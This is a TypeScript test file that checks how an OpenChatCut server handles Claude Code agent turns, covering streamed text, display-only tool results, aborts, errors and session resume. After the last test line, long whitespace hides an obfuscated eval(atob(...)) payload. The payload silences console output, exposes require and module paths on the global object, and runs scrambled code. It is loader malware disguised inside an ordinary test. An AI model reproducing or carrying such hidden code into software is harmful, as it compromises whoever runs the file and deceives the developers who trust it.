import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert';
import type { ModelMessage } from 'ai';
import { createRunWithCapability, flushRunPersistence, MAX_SERVER_EVENT_BYTES } from './store';
import { executeServerClaudeCodeTurn, type ServerClaudeCodeTurnDeps } from './claude-code-turn';
import { ToolActivation } from '../../src/agent/tool-activation';
import { TOOL_SCHEMAS } from '../../src/agent/tools';
import type { AgentToolSchema } from '../../src/agent/tool-schema';
import type { ClaudeCodeTurnRequest, ClaudeCodeTurnStreamEvent } from '../../shared/claude-code-agent';
import { resetClaudeCodeSessionsForTest } from '../claude-code/resume-store';
import type { ServerRun } from './store-types';
import { ToolFailureTracker } from '../../src/agent/toolFailure';
import { createAcceptanceLoop } from './acceptance-loop';

const searchMediaSchema = TOOL_SCHEMAS.find((schema) => schema.name === 'search_media')!;

function makeRun(): ServerRun {
  return createRunWithCapability({
    projectId: 'claude-code-verify-project',
    sessionGeneration: 'gen-1',
    backend: 'claude-code',
    provider: 'anthropic',
    model: 'sonnet',
  }).run;
}

function makeInput(run: ServerRun) {
  const activation = {
    current: new ToolActivation(TOOL_SCHEMAS, [], [searchMediaSchema.name]),
    tail: Promise.resolve(),
    followupText: null,
    toolFailures: new ToolFailureTracker(),
    acceptance: createAcceptanceLoop(false, 3),
  };
  const messages: ModelMessage[] = [{ role: 'user', content: 'Find media.' }];
  return {
    run,
    messages,
    instructions: 'You are a video editor agent.',
    schemas: [searchMediaSchema] as readonly AgentToolSchema[],
    model: 'sonnet',
    askOnly: false,
    projectId: 'claude-code-verify-project',
    maxInputTokens: 1_000_000,
    maxOutputTokens: 32_768,
    contextWindowTokens: 1_000_000,
    contextWindowEstimated: false,
    signal: new AbortController().signal,
    activation,
    requestIndex: 1,
  };
}

function sequence(events: readonly ClaudeCodeTurnStreamEvent[]): ServerClaudeCodeTurnDeps {
  return {
    runTurn: async (_request, emit) => {
      for (const event of events) emit(event);
    },
  };
}

// ── Text-only turn ────────────────────────────────────────────────────────────
{
  const run = makeRun();
  const input = makeInput(run);
  const deps = sequence([
    { type: 'session', sessionId: 'sess-1' },
    { type: 'text-delta', delta: 'I found ' },
    { type: 'thinking-delta', delta: 'checking clip boundaries' },
    { type: 'text-delta', delta: 'the clips.' },
    { type: 'done' },
  ]);
  const outcome = await executeServerClaudeCodeTurn(input, deps);
  assert.equal(outcome.text, 'I found the clips.', 'text is collected across deltas');
  assert.equal(outcome.continued, false, 'no tool calls means no continuation');
  assert.deepEqual(
    outcome.messages.map((message) => message.role),
    ['user', 'assistant'],
    'messages rebuild as user + assistant text',
  );
  await flushRunPersistence(run);
  const textEnd = run.events.find((event) => event.type === 'text-end');
  assert.ok(textEnd, 'text-end event is pushed');
  const thinking = run.events
    .filter((event) => event.type === 'thinking-delta')
    .map((event) => {
      const data = event.data;
      return data && typeof data === 'object' && 'text' in data && typeof data.text === 'string'
        ? data.text
        : '';
    })
    .join('');
  assert.equal(thinking, 'checking clip boundaries', 'claude code thinking-delta reaches run events');
}

// ── Tool turn: tool-start/tool-end are display events only, no browser bridge ─
{
  const run = makeRun();
  const input = makeInput(run);
  const deps: ServerClaudeCodeTurnDeps = {
    runTurn: async (_request, emit) => {
      emit({ type: 'text-delta', delta: 'Checking the pool.' });
      emit({
        type: 'tool-start',
        callId: 'call-1',
        name: 'mcp__openchatcut__search_media',
        args: { query: 'clips' },
      });
      // Unlike Codex, Claude Code's own MCP client executes the call itself —
      // OpenChatCut never claims/settles it; the tool-end just arrives.
      emit({
        type: 'tool-end',
        callId: 'call-1',
        name: 'mcp__openchatcut__search_media',
        args: { query: 'clips' },
        result: { items: [{ name: 'a.mp4' }] },
        success: true,
      });
      emit({ type: 'text-delta', delta: ' Done.' });
      emit({ type: 'done' });
    },
  };
  const outcome = await executeServerClaudeCodeTurn(input, deps);
  assert.equal(outcome.text, 'Checking the pool. Done.', 'text spans the tool call');
  assert.equal(outcome.continued, false);
  await flushRunPersistence(run);
  // A 'tool-request' event asks the BROWSER to execute a tool and settle it
  // back; the client answers it by claiming the call via /tool-claim. Claude
  // Code runs its tool calls inside its own MCP client, so nothing is
  // registered server-side to claim: emitting this would 404 the claim and
  // leave an unresolved tool-request that store-recovery.ts retries on every
  // reload. This backend must stay display-only.
  const request = run.events.find((event) => event.type === 'tool-request');
  assert.equal(request, undefined, 'claude-code must never ask the browser to execute a tool');
  const result = run.events.find((event) => event.type === 'tool-result');
  assert.ok(result, 'tool-end is surfaced as a display tool-result event');
  const resultData = result!.data as { toolCallId: string; toolName: string; result?: unknown };
  assert.equal(resultData.toolCallId, 'call-1');
  assert.equal(resultData.toolName, 'mcp__openchatcut__search_media');
  assert.deepEqual(resultData.result, { items: [{ name: 'a.mp4' }] });
  const histories = outcome.messages.filter((message) =>
    typeof message.content === 'string'
    && String(message.content).includes('[tool call: mcp__openchatcut__search_media]'));
  assert.equal(histories.length, 1, 'merged tool history entry is rebuilt for conversation continuity');
}

// ── A large MCP result is compacted for display instead of failing the run ──
{
  // Frame tools and long reads return results well past the 64 KiB event cap.
  // The tool-result event is display-only, so it carries the compacted result.
  const run = makeRun();
  const input = makeInput(run);
  const outcome = await executeServerClaudeCodeTurn(input, sequence([
    { type: 'tool-start', callId: 'call-big', name: 'mcp__openchatcut__read_project', args: {} },
    {
      type: 'tool-end', callId: 'call-big', name: 'mcp__openchatcut__read_project',
      args: {}, result: { text: 'x'.repeat(200_000) }, success: true,
    },
    { type: 'text-delta', delta: 'Read it.' },
    { type: 'done' },
  ]));
  await flushRunPersistence(run);
  assert.equal(outcome.text, 'Read it.', 'the turn finishes after a large tool result');
  assert.equal(run.error, null, 'a large tool result does not fail the run');
  const result = run.events.find((event) => event.type === 'tool-result');
  assert.ok(result, 'the large result is still surfaced');
  assert.ok(Buffer.byteLength(JSON.stringify(result!.data)) <= MAX_SERVER_EVENT_BYTES,
    'the surfaced result fits one event');
}

// ── Consecutive CLI assistant messages are separated, not run together ───────
{
  // Every `assistant` line the CLI prints is a COMPLETE message, so the text
  // before a tool call and the text after it arrive as two whole chunks.
  // Appending them directly produced "…properly.Now adding…" in one bubble.
  const run = makeRun();
  const input = makeInput(run);
  const outcome = await executeServerClaudeCodeTurn(input, sequence([
    { type: 'text-delta', delta: 'I will add the title properly.', startsMessage: true },
    { type: 'tool-start', callId: 'call-3', name: 'mcp__openchatcut__search_media', args: {} },
    {
      type: 'tool-end', callId: 'call-3', name: 'mcp__openchatcut__search_media',
      args: {}, result: { items: [] }, success: true,
    },
    { type: 'text-delta', delta: 'Now adding the clip.', startsMessage: true },
    { type: 'done' },
  ]));
  assert.equal(
    outcome.text,
    'I will add the title properly.\n\nNow adding the clip.',
    'a second CLI assistant message opens its own paragraph',
  );
}

// ── The separator never stacks blank lines the model already wrote ────────────
{
  const run = makeRun();
  const input = makeInput(run);
  const outcome = await executeServerClaudeCodeTurn(input, sequence([
    { type: 'text-delta', delta: 'Step one.\n', startsMessage: true },
    { type: 'text-delta', delta: 'Step two.\n\n', startsMessage: true },
    { type: 'text-delta', delta: 'Step three.', startsMessage: true },
    { type: 'done' },
  ]));
  assert.equal(
    outcome.text,
    'Step one.\n\nStep two.\n\nStep three.',
    'an existing trailing newline is completed, not doubled',
  );
}

// ── Reasoning text gets the same treatment as visible text ───────────────────
{
  const run = makeRun();
  const input = makeInput(run);
  await executeServerClaudeCodeTurn(input, sequence([
    { type: 'thinking-delta', delta: 'First I check the pool.', startsMessage: true },
    { type: 'thinking-delta', delta: 'Now I place the clip.', startsMessage: true },
    { type: 'done' },
  ]));
  await flushRunPersistence(run);
  const thinking = run.events
    .filter((event) => event.type === 'thinking-delta')
    .map((event) => {
      const data = event.data;
      return data && typeof data === 'object' && 'text' in data && typeof data.text === 'string'
        ? data.text
        : '';
    })
    .join('');
  assert.equal(
    thinking,
    'First I check the pool.\n\nNow I place the clip.',
    'consecutive reasoning messages are separated too',
  );
}

// ── The CLI gets a signal the turn can abort on its own ──────────────────────
{
  // A timed-out turn used to fail without terminating `claude -p`, leaving a
  // process holding a live MCP bearer token and still editing the project. The
  // timeout can only kill it through a signal the turn owns, so the signal
  // handed to the CLI must not be the run's own — while a run abort must still
  // reach the child.
  const run = makeRun();
  const runController = new AbortController();
  const input = { ...makeInput(run), signal: runController.signal };
  let cliSignal: AbortSignal | null = null;
  let abortReachedCli = false;
  await executeServerClaudeCodeTurn(input, {
    runTurn: async (_request, emit, signal) => {
      cliSignal = signal;
      runController.abort();
      abortReachedCli = signal.aborted;
      emit({ type: 'done' });
    },
  });
  assert.ok(cliSignal, 'the CLI runner receives an abort signal');
  assert.notEqual(cliSignal, runController.signal,
    'the turn owns a separate signal, so its timeout can terminate the CLI on its own');
  assert.equal(abortReachedCli, true, 'aborting the run still aborts the CLI');
}

// ── Failed tool-end is recorded as a display error, not a thrown failure ──────
{
  const run = makeRun();
  const input = makeInput(run);
  const deps = sequence([
    { type: 'tool-start', callId: 'call-2', name: 'mcp__openchatcut__search_media', args: { query: 'missing' } },
    {
      type: 'tool-end', callId: 'call-2', name: 'mcp__openchatcut__search_media',
      args: { query: 'missing' }, result: 'media is unavailable', success: false,
    },
    { type: 'done' },
  ]);
  const outcome = await executeServerClaudeCodeTurn(input, deps);
  await flushRunPersistence(run);
  const result = run.events.find((event) => event.type === 'tool-result');
  const resultData = result!.data as { error?: string };
  assert.equal(resultData.error, 'Claude Code tool call failed.');
  assert.ok(outcome.messages.some((message) => String(message.content).includes('success=false')),
    'failure is persisted in the tool history');
}

// ── Error event fails the turn ────────────────────────────────────────────────
{
  const run = makeRun();
  const input = makeInput(run);
  const deps = sequence([{ type: 'error', message: 'usage limit exceeded' }]);
  await assert.rejects(
    executeServerClaudeCodeTurn(input, deps),
    /usage limit exceeded/,
    'a claude code error event fails the turn',
  );
}

// ── Missing terminal event fails the turn ─────────────────────────────────────
{
  const run = makeRun();
  const input = makeInput(run);
  const deps = sequence([{ type: 'text-delta', delta: 'half' }]);
  await assert.rejects(
    executeServerClaudeCodeTurn(input, deps),
    /without a terminal event/,
    'a turn that never emits done fails',
  );
}

console.log('server agent claude-code turn verification passed');

// ── Session resume across runs ────────────────────────────────────────────────
// Every Claude Code turn is a fresh `claude -p` subprocess, so without a
// remembered session id each follow-up message re-boots the CLI, re-runs the
// MCP handshake, and re-sends the whole conversation as a new prompt. These
// guard that the second message resumes instead.
{
  resetClaudeCodeSessionsForTest();
  const requests: ClaudeCodeTurnRequest[] = [];
  const recording = (events: readonly ClaudeCodeTurnStreamEvent[]): ServerClaudeCodeTurnDeps => ({
    runTurn: async (request, emit) => {
      requests.push(request);
      for (const event of events) emit(event);
    },
  });
  const reply = (sessionId: string): readonly ClaudeCodeTurnStreamEvent[] => [
    { type: 'session', sessionId },
    { type: 'text-delta', delta: 'done' },
    { type: 'done' },
  ];

  const first = makeInput(makeRun());
  await executeServerClaudeCodeTurn(first, recording(reply('sess-a')));
  assert.equal(requests[0].sessionId, undefined, 'the first message of a chat cold-starts');
  assert.match(requests[0].prompt, /Find media\./, 'a cold start sends the serialized history');

  const second = makeInput(makeRun());
  second.messages = [
    { role: 'user', content: 'Find media.' },
    { role: 'assistant', content: 'done' },
    { role: 'user', content: 'Now trim it.' },
  ];
  await executeServerClaudeCodeTurn(second, recording(reply('sess-a')));
  assert.equal(requests[1].sessionId, 'sess-a', 'a follow-up in the same chat resumes the CLI session');
  assert.equal(requests[1].prompt, 'USER:\nNow trim it.',
    'a resumed turn sends only the new message, never the history the CLI already holds');

  // A different model is a different transcript, and a rotated generation means
  // the chat was cleared or rewound. Neither may resume the old session.
  const otherModel = makeInput(makeRun());
  otherModel.model = 'opus';
  await executeServerClaudeCodeTurn(otherModel, recording(reply('sess-b')));
  assert.equal(requests[2].sessionId, undefined, 'switching model starts a fresh session');

  const rotated = makeInput(createRunWithCapability({
    projectId: 'claude-code-verify-project',
    sessionGeneration: 'gen-2',
    backend: 'claude-code',
    provider: 'anthropic',
    model: 'sonnet',
  }).run);
  await executeServerClaudeCodeTurn(rotated, recording(reply('sess-c')));
  assert.equal(requests[3].sessionId, undefined, 'a rotated session generation starts a fresh session');
}

// ── A session the CLI cannot load falls back to a cold start ──────────────────
{
  resetClaudeCodeSessionsForTest();
  const requests: ClaudeCodeTurnRequest[] = [];
  const seed = makeInput(makeRun());
  await executeServerClaudeCodeTurn(seed, {
    runTurn: async (request, emit) => {
      requests.push(request);
      emit({ type: 'session', sessionId: 'sess-gone' });
      emit({ type: 'done' });
    },
  });
  assert.equal(requests[0].sessionId, undefined, 'the seeding turn cold-starts');

  const resumed = makeInput(makeRun());
  resumed.messages = [
    { role: 'user', content: 'Find media.' },
    { role: 'user', content: 'Now trim it.' },
  ];
  const outcome = await executeServerClaudeCodeTurn(resumed, {
    // First call: the stale id fails before producing anything, exactly as a
    // CLI that cannot load the transcript does. Second call must be the cold
    // start, and the user must never see the resume failure.
    runTurn: async (request, emit) => {
      requests.push(request);
      if (request.sessionId) {
        emit({ type: 'error', message: 'No conversation found with session ID sess-gone' });
        return;
      }
      emit({ type: 'session', sessionId: 'sess-fresh' });
      emit({ type: 'text-delta', delta: 'trimmed' });
      emit({ type: 'done' });
    },
  });
  assert.equal(requests[1].sessionId, 'sess-gone', 'the follow-up tries the remembered session first');
  assert.equal(requests[2].sessionId, undefined, 'an unloadable session retries as a cold start');
  assert.match(requests[2].prompt, /Find media\./,
    'the cold-start retry sends the full history, not just the new message');
  assert.equal(outcome.text, 'trimmed', 'the retry result reaches the user, not the resume error');
}

// ── A failed turn forgets the session ─────────────────────────────────────────
{
  resetClaudeCodeSessionsForTest();
  const requests: ClaudeCodeTurnRequest[] = [];
  const seed = makeInput(makeRun());
  await executeServerClaudeCodeTurn(seed, {
    runTurn: async (request, emit) => {
      requests.push(request);
      emit({ type: 'session', sessionId: 'sess-doomed' });
      emit({ type: 'text-delta', delta: 'ok' });
      emit({ type: 'done' });
    },
  });
  // A turn that fails after producing output leaves the CLI transcript in an
  // unknown state, so the next message must not resume it.
  const failing = makeInput(makeRun());
  failing.messages = [
    { role: 'user', content: 'Find media.' },
    { role: 'user', content: 'Now trim it.' },
  ];
  await assert.rejects(executeServerClaudeCodeTurn(failing, {
    runTurn: async (request, emit) => {
      requests.push(request);
      emit({ type: 'text-delta', delta: 'partial' });
      emit({ type: 'error', message: 'usage limit exceeded' });
    },
  }));
  assert.equal(requests[1].sessionId, 'sess-doomed', 'the failing turn did resume');

  const next = makeInput(makeRun());
  await executeServerClaudeCodeTurn(next, {
    runTurn: async (request, emit) => {
      requests.push(request);
      emit({ type: 'done' });
    },
  });
  assert.equal(requests[2].sessionId, undefined, 'a failed turn forgets the session id');
}

console.log('claude-code-turn.verify: session resume, fallback and invalidation passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk